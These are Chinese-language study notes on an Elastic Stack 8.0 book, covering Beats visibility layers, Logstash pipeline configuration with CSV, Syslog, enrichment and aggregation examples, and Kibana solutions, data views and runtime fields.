#### 6.8 Summary（p206）

**本章在 web 服务器主机上建立的五层可见性**（p205，总结得很好，建议背下来）：

| # | 层 | 用的 Beat |
|---|---|---|
| 1 | **服务器日志** | Filebeat |
| 2 | **应用与主机指标** | Metricbeat |
| 3 | **系统审计信息** | Auditbeat |
| 4 | **workload 的 uptime 与可用性** | Heartbeat |
| 5 | **主机上的网络流量与使用情况** | Packetbeat |

> [!question] 第 6 章自测
> 1. log 与 metric 的定义区别？
> 2. 7 个官方 Beat 各自的采集对象？Filebeat 支持哪 4 类输入位置？
> 3. `filebeat.config.modules.path` 配的是什么？`modules enable` 命令实际做了什么操作？
> 4. `filebeat setup` 会加载哪 5 类 artifacts？每个 ES 部署需要跑几次？
> 5. Filebeat 与 ES 之间启用 TLS 要注意什么？证书不受信时怎么办？
> 6. `add_host_metadata` / `add_cloud_metadata` 的作用？
> 7. nginx 的 `stub_status` 怎么配？Metricbeat 的 nginx module metricset 与 period？
> 8. system module 采集哪 5 类指标？各自 period 分别多少？为什么要分不同 period？
> 9. Auditbeat 依赖什么框架？采集范围 3 条？file_integrity 监视哪些目录？system module 有哪 5 个 dataset？
> 10. Heartbeat 的 monitor 概念？默认 HTTP 方法？支持哪几种？如何用 JSON 条件判断 ES 集群健康？
> 11. `add_observer_metadata` 的 geo 配置有什么用？为什么多地理位置监控重要（尤其用 CDN 时）？
> 12. Packetbeat 的 `interfaces.device`、`flows.timeout`、`flows.period` 分别是什么？`period: -1` 意味着什么？
> 13. `detect_mime_type` processor 做什么？

---

### 第 7 章 Using Logstash to Extract, Transform, and Load Data（p207）

> [!abstract] 本章主线
> 前面章节的重点之一是如何把数据索引进 ES 并搜索，以及 **index mapping 的正确定义**对下游用例（**算聚合、跑告警、用 ML**）的重要性。
> 本章讲 **Logstash 这类 ETL 工具**如何从各类源系统（**Syslog 流、CSV 文件、消息流平台、或 Beats agent**）**抽取**数据、**转换**成所需格式，然后**加载**进 ES。

> [!tip] 本章覆盖（p207）
> - Understanding the internals of Logstash and the anatomy of a Logstash pipeline
> - Exploring common input, filter, and output plugins
> - Creating pipelines for real-world data-processing scenarios

#### 7.1 Technical requirements（p208）

- 需要一台**装了 Logstash 的虚拟机**，或能在主机上跑 Logstash（见第 2 章）。
- 代码：`https://github.com/PacktPublishing/Getting-Started-with-Elastic-Stack-8.0/tree/main/Chapter7`

#### 7.2 Introduction to Logstash（p208）

**定位**：Logstash 是一个灵活的 **ETL 工具**，用于解决"**把数据转换成对搜索与分析有用的形式**"这一关键挑战。

> [!note] 独立性（p208）
> **Logstash 对 ES 和 Beats 没有真正的依赖**，可用于**任何通用 ETL 用例**；只是它在 Elastic Stack 中扮演关键角色。

**在 Elastic Stack 中的两种主要用法**（必背）：

| 模型 | 说明 | 源 |
|---|---|---|
| **Push model —— 作为摄入前的聚合点** | Logstash 充当数据**接收方**；也能**通过 HTTP 监听**，让任何兼容的源系统发事件过来 | **Beats agent**、**Syslog 流**、HTTP |
| **Pull model —— 作为从各源系统拉取数据的工具** | Logstash **主动抽取**数据 | **Kafka**（或其他事件流）、**tail Logstash 主机上的日志文件**、**轮询 HTTP API**、**读对象存储上的文件（Amazon S3 / GCS）** |

**输入之后，Logstash 可执行的操作**（p209）：

- **解析出重要字段**
- **把非标准的数据格式/codec 转换成 JSON**
- **用上下文信息富化事件**
- **净化（sanitize）字段值**
- **丢弃不必要的事件类型**

> [!note] 两种模型**并不互斥**，**可按需混合使用**。

#### 7.3 Understanding how Logstash works（p209）

Logstash 被设计为**独立组件**运行，用于把数据加载到 ES（及其他目标系统）。它是**基于插件的组件** —— 因此在"支持哪些源/目标系统"和"能做哪些转换"上**高度可扩展**。

**核心概念**（必背）：

| 概念 | 说明 |
|---|---|
| **Logstash instance** | 一个**运行中的 Logstash 进程**。**建议跑在与 ES 分离的主机上**，以保证两个组件都有充裕的计算资源 |
| **Pipeline** | **为处理给定 workload 而配置的一组插件**。一个 Logstash instance **可跑多个 pipeline**（彼此独立） |
| **Input plugin** | 从给定源系统**抽取或接收**数据。清单：`https://www.elastic.co/guide/en/logstash/current/input-plugins.html` |
| **Filter plugin** | 对 incoming 事件**施加转换与富化**。清单：`https://www.elastic.co/guide/en/logstash/current/filter-plugins.html` |
| **Output plugin** | 把数据**加载或发送**到给定目标系统。清单：`https://www.elastic.co/guide/en/logstash/current/output-plugins.html` |

> [!warning] Logstash 不是集群组件（p210，重要）
> **Logstash 不是集群化的组件，也无法感知其他 Logstash 实例**。
> **要高可用与扩展，就用多个 Logstash 实例 + 在实例间做数据负载均衡。**

> [!info] 建议复习原书图表：第 210 页 - 图 7.1 An overview of pipelines in a Logstash instance
> 核心结论：**一个 instance 内可并行多个 pipeline，每个 pipeline 是 input → filter → output 的独立链路**；而**多个 instance 之间没有协调**，所以扩展只能靠外部负载均衡。

**队列**（p210）：Logstash 可在 pipeline 内使用**内存队列**或**基于磁盘的（persistent）队列**。**持久化队列**允许在处理前对来自 input 的事件做**短期缓冲**，从而**提升摄入管道的韧性**，**代价是轻微的性能损失**。

#### 7.4 Configuring your Logstash instance（p210）

设置与配置选项定义在 **`logstash.yml`**。完整清单：`https://www.elastic.co/guide/en/logstash/8.0/logstash-settings-file.html`

**三个值得注意的设置**（必背）：

| 设置 | 说明 | 默认值 |
|---|---|---|
| **`pipeline.batch.size`** | **filter 与 output 插件每次运行时接受的最大事件数**。可根据**事件的大小与复杂度、以及所需转换**来调整，以最大化 Logstash 主机资源利用率 | **125**（**每个 batch、每个 worker 线程**） |
| **`pipeline.batch.delay`** | Logstash **为凑满一个 batch 而等待多久**再派发处理。**若队列中事件不够，延迟时间一过就派发一个更小的 batch** | **50ms** |
| **`queue.type`** | 队列类型。**默认 `memory`**；设为 **`persisted`** 使用磁盘队列。**注意：磁盘队列要求 Logstash 使用的 data path 上有充足磁盘空间**。还有其他队列相关设置可控制队列大小与相关属性 | **`memory`** |

#### 7.5 Running your first pipeline（p211）

> [!warning] Important Note（p211）
> **若用包管理器安装 Logstash**，本章示例**交互式运行时需要以 root 用户运行**；**以 systemd service 运行时使用的是 `logstash` 用户**。

**第一个 pipeline**（stdin → filter 加字段 → stdout）：

```ruby
input {
    stdin {}
}
```

> 输入通过 **standard input** 接口接收；**每个输入都会被存进事件的 `message` 字段**。

```ruby
filter {
    mutate {
        add_field => { "description" => "First pipeline!" }
    }
}
```

> **filter 块是事件处理发生的地方**，可包括**解析、转换、富化、净化**任务。本例给事件加一个 `description` 字段，值为 `"First pipeline!"`；**Logstash 会给通过 input 的每个事件都加上这个字段**。

```ruby
output {
    stdout {}
}
```

```bash
echo -e 'Hello world!' | /usr/share/logstash/bin/logstash -f logstash-pipeline.conf

# 多条事件（\n 表示新行，被 Logstash 解释为独立消息，应产生 2 个事件）
echo 'Hello world x1 \nHello world x2' | /usr/share/logstash/bin/logstash -f logstash-pipeline.conf
```

> [!note] Logstash 自动添加的字段（p212）
> 除 `message` 与 `description` 外，Logstash 还会添加 **`@timestamp`（事件处理时间）**、**`@version`（pipeline 版本）**、**`host`（Logstash 所在主机）** 等额外字段。**其中一些可以在后续小节所示方式下去掉**。

> [!info] 建议复习原书图表：第 212 页 - 图 7.2 The output from your first pipeline；第 213 页 - 图 7.3 The output from the first pipeline with multiple events
> 核心结论：**stdin 的每个换行 = 一个独立事件**；这是后续所有示例"用 `< file` 灌数据"的基础。

#### 7.6 Looking at pipelines for real-world data-processing scenarios（p213）

##### 7.6.1 Loading data from CSV files into Elasticsearch（p213）

用例：**芝加哥出租车行程数据集**（`chicago-taxi-data.csv`，`Chapter7/processing-csv-files`）。**第一行是表头**。

**Step 1 —— input（file 插件读磁盘上的 CSV）**：

```ruby
input {
    file {
    path => "/<your_path_to>/processing-csv-files/chicago-taxi-data.csv"
    start_position => "beginning"
    sincedb_clean_after => "1 s"
  }
}
```

- **`start_position => "beginning"`** —— 告诉 file input 插件 **Logstash 运行时从文件开头读**
- **`sincedb_clean_after => "1 s"`** —— 告诉 Logstash **在 1 秒不活动后忘记当前 file input 的位置**

> [!warning] Important Note（p215）
> **这里用 sincedb 参数是为了能反复重放 CSV 文件做演示**。
> **生产环境中一般应移除该参数** —— 你不会想让同一份数据被重放。
> file input 插件参考：`https://www.elastic.co/guide/en/logstash/8.0/plugins-inputs-file.html`

**Step 2 —— csv filter 解析成 JSON**：

```ruby
    csv {
        skip_header => true
        columns => ["unique_key","taxi_id","trip_start_timestamp","trip_end_timestamp","trip_seconds","trip_miles","pickup_census_tract","dropoff_census_tract","pickup_community_area","dropoff_community_area","fare","tips","tolls","extras","trip_total","payment_type","company","pickup_latitude","pickup_longitude","pickup_location","dropoff_latitude","dropoff_longitude","dropoff_location"]
    }
```

- **`skip_header => true`** —— 跳过文件第一行
- **`columns`** —— 按文件中出现的顺序定义 CSV 列名

**Step 4 —— `dissect` 提取 geo_point 数值**（p216）：

> `pickup_location` 与 `dropoff_location` **不是 geo_point 合规字段**。**ES 接受以逗号分隔的纬度+经度**作为 geo point 值。

```ruby
    dissect {
        mapping => {
            "pickup_location" => "POINT (%{pickup_location} %{+pickup_location})"
            "dropoff_location" => "POINT (%{dropoff_location} %{+dropoff_location})"
        }
    }
```

> [!note] dissect 的 `+` 记号（p217，机制考点）
> **`+` 字符用于追加到事件中已存在的字段**。参考：`https://www.elastic.co/guide/en/logstash/8.0/plugins-filters-dissect.html`

**Step 5 —— `mutate` + `gsub` 把空格换成逗号，并移除不需要的字段**（p217）：

```ruby
    mutate {
        gsub => [
            "pickup_location", " ", ",",
            "dropoff_location", " ", ","
        ]
        remove_field => ["host", "@version", "message", "path"]
    }
```

**Step 6 —— `date` filter 转换两个时间戳**（p218）：

```ruby
    date {
        match => [ "trip_start_timestamp", "yyyy-MM-dd HH:mm:ss zzz"]
        target => "trip_start_timestamp"
    }
    date {
        match => [ "trip_end_timestamp", "yyyy-MM-dd HH:mm:ss zzz"]
        target => "trip_end_timestamp"
    }
```

> **`match`** 定义**字段名与所用时间戳格式**；**`target`** 定义**转换后该字段叫什么**。

**Step 7 —— output**：

```ruby
output {
    stdout {}
    elasticsearch {
        hosts => "http://<your_es_cluster>"
        user => "<your_es_username>"
        password => "<your_password>"
    }
}
```

**Step 8 —— 运行**：

```bash
/usr/share/logstash/bin/logstash -f logstash-taxi.conf
```

> [!info] 建议复习原书图表：第 214 页 - 图 7.4 An overview of the CSV file；第 215 页 - 图 7.5 A pre-processed CSV event；第 216 页 - 图 7.6 A CSV event parsed into JSON；第 217 页 - 图 7.7 Geo point values extracted；第 218 页 - 图 7.8 Timestamp fields parsed into a valid format
> 核心结论：**CSV → JSON 的关键三步是 `csv`（切列）→ `dissect`（从 `POINT (lat lon)` 中抽数值）→ `mutate/gsub`（拼成 `lat,lon`）**；加上 `date` 归一化时间戳和 `remove_field` 清理，就是一份可直接建 geo_point mapping 的干净文档。

##### 7.6.2 Parsing Syslog data sources（p219）

- **Syslog 是基于网络的日志标准**，广泛用于 Linux 系统、应用与设备；**Syslog 消息遵循明确定义的规范**来结构化日志。

> [!warning] Important Note（p220）
> 本场景的输入通过 **stdin** 获得。**开发阶段测试不同 pipeline 定义时用 stdin 很方便**；**生产环境应使用基于文件或网络的 input 以保证韧性**。

**Step 2 —— `grok` 提取关键 Syslog 字段**（p220）：

```ruby
    grok {
        match => { "message" => "%{SYSLOGTIMESTAMP:event.start} %{SYSLOGHOST:host.hostname} %{DATA:process.name}(?:\[%{POSINT:process.pid}\])?: %{GREEDYDATA:event.message}" }
    }
```

- **grok processor 用于从任意文本值中提取字段并结构化**；**Grok pattern 基于 RegEx 构建**，**也可添加自己的 Grok pattern**。
- 参考：`https://www.elastic.co/guide/en/logstash/8.0/plugins-filters-grok.html`

**Step 3-4 —— 用条件处理不同进程的日志格式**（p221-222）：

> 已成功提取 `event.start`、`process.name`、`host.hostname`，但 **`event.message` 字段仍含有应被提取出来的有用数据**。且 **Syslog 数据包含来自多个进程的日志，每个进程有自己的日志格式**。

以 `sshd(pam_unix)` 进程为例：

```ruby
    if [process.name] == "sshd(pam_unix)" {
        dissect {
            mapping => {
                "event.message" => "%{event.outcome}; %{event.message}"
            }
        }
        kv {
            source => "event.message"
            target => "sshd"
            whitespace => "strict"
        }
    }
```

> [!note] 组合拳说明（p222）
> 先用 **`dissect`** 切出一个 `event.outcome`，再把**剩余部分交给 `kv`（key-value）filter** 提取相应字段。
> pipeline 定义文件里**还有几个类似的条件分支来处理写入 Syslog 的不同进程**，用的都是已介绍过的 filter 插件。

**Step 5 —— 运行**：

```bash
/usr/share/logstash/bin/logstash -f logstash-syslog.conf < linux-system.log
```

> [!info] 建议复习原书图表：第 219 页 - 图 7.9 An overview of raw Syslog messages；第 220 页 - 图 7.10 Extracted base Syslog events；第 221 页 - 图 7.11 An example of an sshd(pam_unix) event；第 222 页 - 图 7.12 Fields specific to the event extracted out for analysis
> 核心结论：**Syslog 解析的通用套路是"grok 打底抽公共字段 + 按 `process.name` 条件分支做二次解析"**——因为不同进程的日志格式天然不同。

##### 7.6.3 Enriching events with contextual data（p222）

**为什么富化**：ETL workload 的关键用例之一是**用上下文信息富化事件，使数据在下游消费时有意义**。两类：

1. **把来自异构系统的数据关联到你的事件上下文中**（如**用目录系统获取的用户详细信息来富化用户名**）
2. **对某个字段做推断以使分析更直接**（如**识别公网 IP 对应的地理位置**）

**Step 2 —— input（数据已是 JSON，直接设 codec）**（p223）：

```ruby
input {
    stdin {
        codec => "json"
    }
}
```

**Step 3 —— `geoip` 富化**（p223）：

```ruby
    geoip {
        source => "destination.ip"
        target => "destination.geo"
    }
```

> [!warning] Important Note（p224）
> **Geo IP 查询只对公网 IP 有效，对 `source.ip` 这类私有 IP 值无效。**

> [!note] 富化的下游价值（p224）
> 例如：**一个 ML job 可以把日志中出现的罕见地理位置识别为异常行为的指示器**（呼应第 5 章的 `source.geo.country_name` influencer）。

**Step 7-8 —— `translate` filter 用字典文件富化用户信息**（p225）：

> **`translate` filter 插件**可用于**在主机系统上的一个字典文件中查找事件中的某个字段**。
> 字典文件 `user-lookup.json` 的结构：**查找字段作为 JSON key，富化细节作为与该 key 关联的对象**。

```ruby
    translate {
        dictionary_path => "/<path_to>/enrich-events/user-lookup.json"
        destination => "user"
        field => "user.name"
        fallback => "user_not_found"
    }
```

> 查找得到的字段会**加到事件中的 `user` 对象下**（由 `destination` 定义）；查不到时用 **`fallback`** 值。

**Step 9 —— 用条件做安全检测打标**（p226-227）：

```ruby
    if [event.action] == "threat_filter" and [event.outcome] == "allowed" {
        mutate {
            add_field => {
                "threat_match.outcome" => true
                "threat_match.severity" => 2
                "threat_match.rule_name" => "FW_ALLOWED_THREAT"
            }
        }
    }
```

**Step 10 —— 运行**：

```bash
/usr/share/logstash/bin/logstash -f logstash-firewall-enrich.conf < firewall.log
```

> [!info] 建议复习原书图表：第 223 页 - 图 7.13 An overview of firewall logs；图 7.14 An original event parsed into JSON；第 224 页 - 图 7.15 The firewall log enriched with geo IP information；第 225 页 - 图 7.16 An overview of the user lookup file；第 226 页 - 图 7.17 The firewall log enriched with user information；第 227 页 - 图 7.18 The firewall log enriched with a potential security detection
> 核心结论：**三种富化手法各有分工**：`geoip` = 系统内置推断；`translate` = 外部字典查表（带 fallback）；`mutate add_field` + 条件 = 基于字段组合的**业务规则判定**。

##### 7.6.4 Aggregating event streams into a single event（p228）

**动机**：某些场景下**日志量可能非常高**，使得**采集、转换并存储每一个单独事件用于分析**变得**昂贵且资源密集**。某些用例下，**采集 incoming 事件的聚合视图就足够了，而不必每条都存**。
本场景：**在摄入 ES 之前，把一个给定用户在一段时间窗口内的网络活动做汇总**。

**Step 2 —— input（仍是 JSON codec）**：

```ruby
input {
    stdin {
        codec => "json"
    }
}
```

**Step 3 —— 先转成 integer 以便聚合**：

```ruby
    mutate {
        convert => {
            "client.bytes" => "integer"
            "server.bytes" => "integer"
        }
    }
```

**Step 4 —— `aggregate` filter**（p229）：

```ruby
    aggregate {
        task_id => "%{user.name}"
        code => "
# define and set total_client_bytes to zero if it does not exist
                map['total_client_bytes'] ||= 0;
                map['total_client_bytes'] += event.get('client.bytes');
                # define and set total_server_bytes to zero if it does not exist
                map['total_server_bytes'] ||= 0;
                map['total_server_bytes'] += event.get('server.bytes');
                "
        push_map_as_event_on_timeout => true
        timeout_task_id_field => "user.name"
        timeout => 5
        timeout_code => "event.set('client_bytes_summary', event.get('total_client_bytes') > 1)"
  }
```

| 参数 | 作用 |
|---|---|
| **`task_id`** | **按什么分组**（本例为 `%{user.name}`） |
| **`code`** | **Ruby 代码**，计算 `client.bytes` 与 `server.bytes` 的和 |
| **`push_map_as_event_on_timeout`** | **超时窗口结束时把求和结果作为一个事件推出去** |
| **`timeout`** | **聚合进行的时间窗口**；**本例 5 秒**，**可设更大间隔以获得更激进的聚合** |
| **`timeout_task_id_field`** | 超时事件里承载 task_id 的字段名（本例 `user.name`） |
| **`timeout_code`** | 超时时执行的 Ruby 代码（本例设置一个布尔字段） |

参考：`https://www.elastic.co/guide/en/logstash/8.0/plugins-filters-aggregate.html`

**Step 5 —— 丢弃原始事件**（p230）：

```ruby
  if [event.action] == "threat_filter" {
      drop {}
  }
```

**Step 6 —— 运行**：

```bash
/usr/share/logstash/bin/logstash -f logstash-firewall-agg.conf
# 启动后把 firewall.log 内容粘贴进控制台并回车，
# 等待 aggregation 插件的 timeout 后即可在控制台看到聚合结果
```

> [!warning] 易错点
> `aggregate` 是**有状态**的 filter：它依赖 **task_id 分组 + 超时窗口**。**Logstash 跑多个 worker 时，同一 task_id 的事件必须落到同一 worker** 才能正确聚合（生产上常需把 `pipeline.workers` 设为 1 或用 `ecs_compatibility` 相关设置）。这一点原书未展开。

##### 7.6.5 Processing custom logs collected by Filebeat using Logstash（p231）

**场景**：**在多源系统产生数据的环境中，基于 agent 的数据采集机制是常见的架构模式**。Filebeat 可采集日志文件并发送到 ES，**或在需要进一步处理时发给 Logstash**。
本例：**Filebeat 采集 `access.log`（标准 Apache access log）→ 发给 Logstash 解析 → Logstash 加载到目标系统**。

**Step 1 —— `filebeat.yml`**：

```yaml
filebeat.inputs:
- type: log
  paths:
    - /.../path_to/logs-filebeat-logstash/access.log
output.logstash:
  hosts: ["127.0.0.1:5044"]
```

> [!note] 本例假设 **Logstash 与 Filebeat 跑在同一台主机**；**若 Logstash 单独跑，改 `output.logstash` 里的 IP 即可**。

**Step 3 —— Logstash 用 `beats` input 插件监听 5044**：

```ruby
input {
    beats {
        port => 5044
    }
}
```

**Step 4 —— 用 `%{COMBINEDAPACHELOG}` Grok pattern 解析**（p232）：

```ruby
filter {
    grok {
        match => { "message" => "%{COMBINEDAPACHELOG}"}
    }
    mutate {
        remove_field => ["host", "@version", "message"]
    }
}
```

**运行**：

```bash
# 1. 先启动 Logstash 监听 Filebeat 的数据
/usr/share/logstash/bin/logstash -f logstash-filebeat.conf

# 2. Logstash 启动后再启动 Filebeat 采集并发送数据
/usr/share/filebeat/filebeat -c filebeat.yml
```

> [!info] 建议复习原书图表：第 231 页 - 图 7.21 An overview of Apache access logs；第 233 页 - 图 7.22 A Filebeat event processed on Logstash
> 核心结论：**`%{COMBINEDAPACHELOG}` 是内置的 Grok pattern，一行搞定标准 Apache 日志**——这就是"有开箱即用模块/模式就别手写正则"的价值。

#### 7.7 Summary（p234）

> [!question] 第 7 章自测
> 1. Logstash 的 push model 与 pull model 各是什么？各举 2 个源？两者互斥吗？
> 2. instance / pipeline / input / filter / output plugin 五个概念？
> 3. 为什么建议 Logstash 与 ES 部署在不同主机？
> 4. Logstash 能不能集群？怎么做高可用与扩展？
> 5. 内存队列 vs 持久化队列的取舍？启用持久化队列要注意什么？
> 6. `pipeline.batch.size` 与 `pipeline.batch.delay` 的默认值？`queue.type` 默认值？
> 7. 第一个 pipeline 里 Logstash 自动加了哪 3 个字段？
> 8. CSV 场景用了哪 5 个 filter/plugin？`sincedb_clean_after` 为什么要设、生产要不要设？
> 9. `dissect` 里 `+` 记号的含义？geo_point 在 ES 里要求什么格式？
> 10. Syslog 场景：grok pattern 抽了哪 5 个字段？为什么要按 `process.name` 分支？`kv` filter 做什么？
> 11. 生产环境为什么不该用 stdin 做 input？
> 12. `geoip` 对什么 IP 有效？`translate` 的 4 个关键参数？
> 13. `aggregate` 的 `task_id`、`timeout`、`push_map_as_event_on_timeout` 分别做什么？怎么丢弃原始事件？
> 14. Filebeat → Logstash 的默认端口是多少？用了什么 input 插件？Apache 日志用哪个 Grok pattern？

---

### 第 8 章 Interacting with Your Data on Kibana（p235）

> [!abstract] 本章主线
> ES 强大而多用途，但**与它交互的唯一方式是通过其 REST API**（创建管理索引、摄入文档、跑查询、聚合大数据集）。**Beats 与 Logstash 擅长采集并加载数据**，而 **Kibana 在 Elastic Stack 中扮演关键角色**：让用户**可视化、与数据交互、并在数据之上构建用例**。
> Kibana 也是用户**消费开箱即用方案（Enterprise Search、Security、Observability）以及管理与配置底层 ES 集群**的主要方式。

> [!tip] 本章覆盖（p236）
> - Core Kibana concepts and the turnkey solutions on the Elastic Stack
> - Using Kibana dashboards to analyze and visualize data
> - Building data-driven presentations using **Canvas**
> - Working with geospatial data using **Kibana Maps**
> - Setting up alerts and actions on data

#### 8.1 Technical requirements（p236）

- 需要一个**连接到 ES 部署的 Kibana 实例**（配置方式见第 2 章）。
- 代码：`https://github.com/PacktPublishing/Getting-Started-with-Elastic-Stack-8.0/tree/main/Chapter8`

**加载本章数据集**（`Chapter8/trips-dataset`，**单个乘客一段时间内的飞行行程日志**）：

| 文件 | 作用 |
|---|---|
| **A. `flights-template.json`** | ES **索引模板**，描述数据集中各字段的 schema/mapping |
| **B. `load.sh`** | 把索引模板加载进 ES 的辅助脚本（**也可改用 Kibana Dev Tools 加载**） |
| **C. `logstash-trips.conf`** | 把数据集加载进 ES 的 Logstash pipeline |
| **D. `trips.csv`** | 飞行行程日志数据，本章用它构建用例 |

```bash
# 2. 加载索引模板（按提示输入 ES URL、用户名、密码）
./load.sh

# 3. 更新 logstash-trips.conf 的 elasticsearch output 块凭据后灌数据
logstash-8.0.0/bin/logstash -f logstash-trips.conf < trips.csv

# 4. 确认数据
GET trips/_search
```

#### 8.2 Getting up and running on Kibana（p237）

**为什么需要 Kibana**：把数据采集并摄入 ES 只是"从数据集中提取洞察并构建有用成果"这一挑战的**一半**。
ES 层面**功能齐全且有良好文档的 REST API 非常有用**，**尤其当你的应用与系统以程序化方式消费查询与聚合响应时**。但**最终用户更愿意使用直观的可视化界面**来构建可视化，以**理解业务数据趋势、诊断应用中的 bug、在环境中狩猎威胁**。

**Kibana 的架构特性**（必背）：

| 特性 | 说明 |
|---|---|
| **角色** | 与 ES 集群交互的**主要 UI**；**在某种程度上**也与 **Logstash**、**Beats** 等组件交互 |
| **依赖** | **必须有可用的 ES 集群，Kibana 才能运行**。底层 ES 集群用于**实现状态、设置及其他数据的持久化** |
| **无状态** | **Kibana 实例本身是无状态的（stateless）** |
| **非集群** | **Kibana 实例也不是集群化组件** —— **它们不与其他 Kibana 实例交互以分担任务与 workload** |
| **多实例** | **可以配置多个 Kibana 实例连到同一个 ES 集群** —— 这对**实现 Kibana 层面的高可用与可扩展性**尤其有用 |

> [!info] 建议复习原书图表：第 238 页 - 图 8.1 Load balancing across multiple Kibana instances
> 核心结论：**Kibana 无状态 + 状态都在 ES → 因此可以在 Kibana 前面加负载均衡器横向扩多实例**；这与 Logstash（无状态但不感知彼此，靠输入侧负载均衡）的扩展方式不同。

#### 8.3 Solutions in Kibana（p238）

栈上**开箱即用方案有三个主要关注领域**；用户也可**利用 Kibana 的通用数据分析、可视化、建模与绘图能力**，结合栈上其他部分的**通用 ETL、搜索与聚合能力**，**在任何其他领域构建方案**。

##### 8.3.1 Observability solution（p238）

让**开发者与 SRE**把环境中的**日志、指标与应用性能指标集中到一处**。由以下 Kibana app 组成（可从导航菜单进入）：

| App | 作用 |
|---|---|
| **Overview** | **配置与接入新数据源**、**监控各数据源的日志健康度与事件率**，以及环境中可观测性各方面活动的概览 |
| **Logs** | 对环境中的日志数据做**便捷搜索、过滤与实时流式展示（live streaming）** |
| **Metrics** | 便捷可视化环境中**主机、基础设施或容器指标**；**支持来自单个主机、云厂商以及 Kubernetes 集群的数据** |
| **APM** | 可视化与分析环境中应用或服务的**应用性能指标**；**支持分布式追踪** —— 可查看**一次用户交互或任务如何穿越应用架构的多层（跨不同服务）**，以发现**可能影响用户体验与系统性能的 bug 与瓶颈** |
| **Uptime** | 环境中**服务、资产或基础设施的 uptime 与可用性概览** |
| **User Experience** | 可视化来自**前端应用的用户体验指标**，以理解并追踪**可能影响用户体验与搜索引擎排名**的问题 |

##### 8.3.2 Security solution（p239）

让**安全分析师与威胁猎人**理解、上下文化并响应环境中的安全威胁；提供 **SIEM** 与 **EDR** 两类能力。Security app 包含：

| 能力 | 作用 |
|---|---|
| **Overview** | 列出环境中的**安全检测、告警与事件计数** |
| **Detections** | 提供**产生告警的检测类型**随时间的详细信息，以及**深入告警细节以做分诊与调查**的视图 |
| **Hosts** | 概览**跨多个数据源观测到的所有不同主机**；还可查看**成功/失败的认证请求、唯一 IP 地址、uncommon processes、事件**等有趣的主机指标 |
| **Network** | 可视化环境中**基于网络的通信概览**；展示**表示网络流源/目的地理位置的地图**，以及**按关键网络协议分解的重要统计** |
| **Timelines** | 让分析师**围绕一条关键信息检视并理解事件的流向**；提供一种**把调查相关数据缝合在一起**的机制，帮助分析师对潜在威胁做决策 |
| **Cases** | 让分析师**就一个潜在安全问题协作**：**做相关记录并引用相关日志** |
| **Administration** | 为 **EDR 能力（Elastic Endpoint Security，作为 Elastic Agent 的一部分提供）** 定义**端点配置策略** |

##### 8.3.3 Enterprise Search solution（p239）

让**开发者与内容管理者**为 app、网站或工作场所创建无缝的搜索体验：

| 产品 | 作用 |
|---|---|
| **App Search** | 在 ES 之上提供**开箱即用、对开发者友好的 API**，用于**创建与管理网站和应用的搜索体验**；为内容管理者提供**直观的功能来调整相关性与排序**；**Analytics** 帮助理解**人们在搜什么、以及多容易找到内容** |
| **Workplace Search** | 为企业内一系列**企业应用与内容仓库**提供**单一窗格（single pane of glass）**的界面。数据源包括**邮件、文件共享/协作工具（Google Drive、OneDrive）、GitHub、Slack** 等；**构建在 ES 之上**，为员工提供友好界面 |

> [!warning] 原文笔误（p240）
> 原书 Worldplace Search 描述中写作 "provides a single **pane-pane-of-gearch** interface" —— 明显是 **"pane of glass"** 的排版错误（音节被打乱重复）。

##### 8.3.4 通用分析能力（所有方案都能用的 5 项）（p240）

| 能力 | 作用 |
|---|---|
| **Discover** | 在 ES 索引上**搜索与过滤文档**；用户可便捷地**探查细粒度的事件级信息并跨数据源 pivoting** |
| **Dashboards** | 组合直观的可视化以理解数据集中的趋势与洞察；**可视化重度利用 ES 的数据聚合能力** |
| **Canvas** | 用 **ES 的实时数据**创建**图形化演示（presentations）**。**Dashboard 面向分析阶段消费；Canvas 用于向更偏管理层的受众呈现洞察** |
| **Maps** | 可视化并处理 ES 上的**地理空间数据** |
| **Machine Learning app** | 创建并配置**有监督与无监督 ML job** 以分析 ES 数据集 |

#### 8.4 Kibana data views（p240）

**data view 是什么**（必背）：

- 它**决定在一个给定查询、dashboard、告警或 ML job 配置中，会寻址哪些底层 ES 索引**。
- 它还**缓存底层 ES 索引的一些元数据**，包括**一组索引中的字段名与数据类型（schema）**；这些缓存数据**在创建和使用可视化时被 Kibana 界面使用**。
- **时序数据场景**：data view 可**配置给定索引中含时间戳的字段名** —— 这让 Kibana 能把查询、dashboard 等**收窄到底层索引上合适的时间范围**，从而**得到快速高效的结果**。
  - **屏幕右上角的通用日期时间选择器**允许**精细控制时间范围**。
  - **若 data view 未配置时间字段，时间选择器将不可用。**
- data view 还可**指定字段在可视化上应如何格式化与渲染**。例：**`source.bytes` 这个 integer 字段可被表示为 bytes**，从而**自动把值格式化为 MB、GB 等人类可读单位**。

**为 trips 数据集创建 data view**（p241）：

1. Kibana 左上角导航菜单 → **Stack Management**
2. **Kibana** 区 → **Data Views** → **Create data view**
3. 名称填 **`trips`** → Next
4. **Time field 选 `StartDate`** → Create data view

> [!note] 术语变迁（p241 Note）
> **Data views 在旧版 Kibana 中被称为 "index patterns"**。本书某些部分以及在线参考/文档中**可能仍称其为 index patterns**。

##### 8.4.1 Runtime fields in data views（p242）

- **可以在 Kibana 的 data view 中映射 runtime field**。
- **与索引中的常规字段不同，runtime field 由 ES 在搜索时计算**。
- **好处**：**省去了修改源系统日志格式或改动 ETL 配置这些耗时的过程**，就能构建用例。

**示例：造一个 `Route` 字段**（把 `StartAirport` 与 `EndAirport` 合成一个值）：

1. 导航菜单 → **Stack Management** → **Data Views**
2. 点击之前创建的 **`trips` index pattern** 以查看所有字段
3. 点 **Add field**
4. 字段名设为 **`Route`**，类型设为 **`Keyword`**
5. 点 **Set value** 定义脚本：

```
emit(doc['StartAirport'].value + ">" + doc['EndAirport'].value);
```

6. 保存并回到 **Discover** 查看 runtime field 效果

> [!warning] 权衡（呼应第 4 章）
> Runtime field 的代价是**每次搜索都要计算**。第 4 章已明确其定位是"**施加临时或一次性的变更，而不是在每个搜索请求上用**"。本例这种"两个已有字段的简单拼接"是典型适用场合。

> [!info] 建议复习原书图表：第 241 页 - 图 8.2 Trips data view；第 242 页 - 图 8.3 Trips data on Discover；第 243 页 - 图 8.4 A runtime field configuration for the Route field
> 核心结论：**data view = 索引范围 + 时间字段 + 字段格式 + runtime field**；它本身**不存数据**，只是 Kibana 侧的一层"视图定义"。

#### 8.5 Visualizing data with dashboards（p244）

**Dashboard 是 Kibana 中可视化数据集以理解数据含义的主要工具**。用户通常**在 Kibana 上的大部分时间花在 dashboard 上**；**设计良好的 dashboard 能高效传达重要指标、活动趋势以及任何需要留意的潜在问题**。

